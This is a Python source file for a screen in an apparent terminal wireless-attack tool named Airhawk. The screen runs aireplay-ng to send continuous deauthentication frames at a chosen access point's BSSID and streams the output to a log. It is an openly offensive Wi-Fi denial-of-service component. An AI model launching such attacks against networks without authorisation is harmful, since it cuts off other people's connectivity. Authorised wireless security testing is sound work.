import subprocess
from typing import TYPE_CHECKING

from textual import work
from textual.app import ComposeResult
from textual.binding import Binding
from textual.screen import Screen
from textual.widgets import Footer, Header, Label, Log

if TYPE_CHECKING:
    from airhawk.app import AirhawkApp


class DoSRunning(Screen):
    arp_deauth: subprocess.Popen[bytes]
    app: AirhawkApp
    BINDINGS = [Binding("escape", "app.pop_screen", "Back")]

    def __init__(self, protocol: str, bssid: str, essid: str, channel: str):
        super().__init__()
        self.bssid = bssid
        self.essid = essid
        self.channel = channel
        self.protocol = protocol

    def compose(self) -> ComposeResult:
        yield Header(True, name="Airhawk")
        yield Label(
            f"Target: {self.essid or self.bssid}  ({self.protocol})  CH:{self.channel}"
        )
        yield Label("Press escape to stop the attack")
        yield Log(id="attack-log")
        yield Footer()

    def on_mount(self):
        self.run(self.bssid)

    @work(exclusive=True, thread=True)
    def run(self, bssid: str):
        if not self.app.iface:
            self.app.call_from_thread(self.notify, "No interface", severity="error")
            return
        self.app.call_from_thread(
            self.notify,
            "Deauthenticate started, press escape to stop the attack",
        )
        try:
            self.arp_deauth = subprocess.Popen(
                ["aireplay-ng", "-D", "--deauth", "0", "-a", bssid, self.app.iface],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
            )
            assert self.arp_deauth.stdout
            for line in self.arp_deauth.stdout:
                self.log_line(line.decode(errors="ignore").strip())
        finally:
            self.stop()

    def on_unmount(self):
        self.workers.cancel_all()
        self.stop()

    def stop(self):
        for proc in [
            self.arp_deauth,
        ]:
            if proc and proc.poll() is None:
                proc.terminate()

    def log_line(self, text: str):
        self.app.call_from_thread(self.query_one("#attack-log", Log).write_line, text)
